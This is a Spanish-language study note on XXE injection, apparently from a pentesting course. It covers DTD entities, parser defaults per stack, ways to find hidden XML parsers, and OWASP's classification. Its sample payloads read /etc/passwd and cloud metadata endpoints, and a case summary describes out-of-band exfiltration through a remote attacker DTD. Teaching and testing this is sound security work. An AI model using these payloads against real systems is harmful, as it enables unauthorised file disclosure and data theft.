---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XXE
  - Tipo/Introduccion
Descripción: "Las entidades externas del DTD convierten un parser XML en un lector de ficheros y un cliente HTTP, y en 2026 el problema es de configuración del parser"
Fecha de actualización: 2026-12-11
Nota previa: "[[13b - Playbook de IDOR]]"
Nota siguiente: "[[15 - Divulgación de archivos locales]]"
Area: "[[XXE.base|XXE]]"
---
<mark style="background: #ADCCFFA6;">Un `XXE` (*XML External Entity*) ocurre cuando un parser XML resuelve entidades definidas por el atacante</mark>. La especificación de XML incluye un mecanismo para que un documento haga que el parser vaya a buscar contenido a otro sitio, y ese "otro sitio" puede ser un fichero local o una URL.

Dicho de otro modo: el parser deja de ser un lector de datos y se convierte en <mark style="background: #FFB86CA6;">un lector de ficheros y un cliente HTTP que opera desde dentro de la red del servidor</mark>.

> [!example]+ Caso real — Facebook XXE vía Word · $6.300
> Mohamed Ramadan subió un `.docx` —que por dentro es un ZIP de ficheros XML— a la página de empleo de Facebook, con un payload OOB de *parameter entities*: un `<!ENTITY % file SYSTEM "file:///etc/passwd">` más un `<!ENTITY % dtd SYSTEM "http://IP/ext.dtd">` remoto que definía el callback de exfiltración. Los logs de su propio servidor confirmaron que Facebook resolvió la DTD externa.
>
> Dos lecciones: <mark style="background: #FF5582A6;">prueba XXE en todo formato basado en XML</mark> —`.docx`, `.xlsx`, `.pptx`, `.svg`—, no solo en XML crudo; y si rechazan el informe por "no reproducible", la evidencia está en tus propios logs.

# XML y DTD: solo lo que hace falta

Un documento XML es un árbol de elementos. Las piezas que importan para el ataque son solo dos:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY company "Inlane Freight">
]>
<email><body>Hola, &company;</body></email>
```

- El **`DOCTYPE`** abre la declaración de tipo de documento (`DTD`), que originalmente servía para validar la estructura. Puede ir embebido —como arriba— o referenciar un fichero externo.
- Una **`ENTITY`** es una variable: el parser sustituye `&company;` por su valor. Hasta aquí, inofensivo.

<mark style="background: #FF5582A6;">La palabra clave que lo cambia todo es `SYSTEM`</mark>, que hace que el valor de la entidad sea el **contenido de un recurso externo**:

```xml
<!DOCTYPE email [
  <!ENTITY fichero SYSTEM "file:///etc/passwd">
  <!ENTITY interno SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
```

Cuando el parser resuelve `&fichero;`, lo reemplaza por el contenido real del fichero. Si ese valor acaba en la respuesta, lo lees. Existe también `PUBLIC`, pero en la práctica `SYSTEM` es lo que se usa.

# Las tres variantes, y cuál te toca

Esta clasificación es la que organiza las notas siguientes, y conviene tenerla clara desde el principio porque determina cuánto trabajo cuesta el ataque:

| Variante | Condición | Cómo se lee el dato | Nota |
| - | - | - | - |
| **In-band** | La aplicación refleja el valor de algún elemento | Directamente en la respuesta | [[15 - Divulgación de archivos locales\|15]] |
| **Error-based** | No refleja, pero devuelve el mensaje de error del parser | El contenido del fichero se filtra **dentro** del error | [[17 - Divulgación avanzada de archivos\|17]] |
| **Out-of-band (ciego)** | Ni refleja ni muestra errores | <mark style="background: #FFB86CA6;">El parser te lo envía a tu servidor</mark> | [[18 - Exfiltración de datos ciega (OOB)\|18]] |

<mark style="background: #8000E1A6;">El orden de prueba es siempre ese</mark>: comprueba el reflejo, luego los errores, y solo entonces monta la infraestructura OOB. Cada paso cuesta más que el anterior.

El procedimiento completo —el inventario, el orden de prueba y los ocho criterios de abandono— está en [[21 - Playbook de XXE]].

# Detectar que hay un parser XML detrás

Antes de cualquier payload hay que saber si el endpoint parsea XML, y la respuesta no siempre es visible:

| Señal | Qué hacer |
| - | - |
| `Content-Type: application/xml`, `text/xml`, `application/soap+xml` | Objetivo directo |
| La petición es JSON | <mark style="background: #FF5582A6;">Cambiar el `Content-Type` a `application/xml` y convertir el cuerpo</mark>: muchas APIs aceptan los dos y solo documentan uno |
| Subida de `.docx`, `.xlsx`, `.pptx` | Son ZIP con XML dentro: descomprimir, inyectar en `[Content_Types].xml` o `document.xml`, recomprimir — detalle en [[08 - Archivos comprimidos y documentos - ZIP Slip, symlinks y XXE en OOXML\|OOXML como vector]] |
| Subida de `.svg` o de imágenes | SVG **es** XML |
| Subida de `.xml`, `.xsd`, `.xsl`, `.rss`, `.gpx`, `.kml`, `.plist` | Todos XML |
| Login federado (SAML) | La aserción es XML firmado ([[11 - Introducción a SAML\|SAML]]) |
| Importación de datos o feeds de configuración | A menudo acepta XML sin anunciarlo |

<mark style="background: #FFB8EBA6;">La segunda fila es la que más XXE inesperados destapa</mark> y cuesta una petición: la mayoría de frameworks registran varios *body parsers* y eligen por el `Content-Type`, así que un endpoint "de JSON" puede tener un parser XML activo que nadie configuró.

# Relevancia en 2026: por qué esto es una misconfiguración

> [!warning]+ Los defaults han cambiado, y el material de 2021 no lo refleja
> La mayoría de parsers ya **no** resuelven entidades externas por defecto. Lo que queda es el stack mal configurado o desactualizado:
>
> | Stack | Estado por defecto |
> | - | - |
> | **PHP** | Desde `libxml2 2.9` las entidades externas están desactivadas. Requiere un `libxml_disable_entity_loader(false)` explícito o una versión vieja |
> | **Java** | <mark style="background: #FF5582A6;">El ecosistema más vulnerable</mark>: `DocumentBuilderFactory`, `SAXParser` y `XMLReader` vienen inseguros salvo que se active `FEATURE_SECURE_PROCESSING` o se deshabiliten los DTD. Además permite listar directorios y usa los esquemas `jar://` y `netdoc://` |
> | **.NET** | Seguro desde `.NET 4.5.2`; vulnerable antes, o con un `XmlResolver` puesto a mano |
> | **Python** | `xml.etree` no resuelve entidades externas; `lxml` sí lo hace si se le pide, y `defusedxml` existe precisamente para cubrir el resto |
>
> Y dónde sigue vivo: **SOAP**, **SAML**, **SVG**, documentos **OOXML**, **RSS/Atom**, `XML-RPC`, y cualquier endpoint que acepte XML aunque no lo anuncie.

Eso explica el movimiento en la clasificación de OWASP. XXE fue categoría propia en 2017 (`A4:2017`), se integró en *Security Misconfiguration* en 2021, y en el [OWASP Top 10:2025](https://owasp.org/Top10/2025/A02_2025-Security_Misconfiguration/) sigue ahí —`CWE-611` es una de las debilidades notables de la categoría—, con un dato que cambia la lectura: <mark style="background: #FFB86CA6;">*Security Misconfiguration* subió del puesto 5 al **2**</mark>, con el 100 % de las aplicaciones analizadas presentando alguna misconfiguración.

<mark style="background: #8000E1A6;">La conclusión práctica no es que el XXE haya muerto, sino que ha cambiado de sitio</mark>: ya no lo encuentras probando el endpoint principal de una aplicación moderna, lo encuentras en el componente antiguo, en el servicio SOAP interno, en el conversor de documentos y en la biblioteca que alguien configuró a mano hace ocho años. Buscar XXE en 2026 es, sobre todo, un ejercicio de inventario.

El ataque base es el reflejo directo: [[15 - Divulgación de archivos locales]].

> [!info]+ Fuentes de referencia
> - [OWASP Top 10:2025 — A02 Security Misconfiguration](https://owasp.org/Top10/2025/A02_2025-Security_Misconfiguration/) — el ascenso al puesto 2 y el mapeo de `CWE-611`.
> - [OWASP — XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html) — los *flags* por parser y lenguaje.
> - [PortSwigger — XML external entity (XXE) injection](https://portswigger.net/web-security/xxe)
> - [HackTricks — XXE](https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity)
> - HTB Academy — *Web Attacks* (módulo base, 2021)
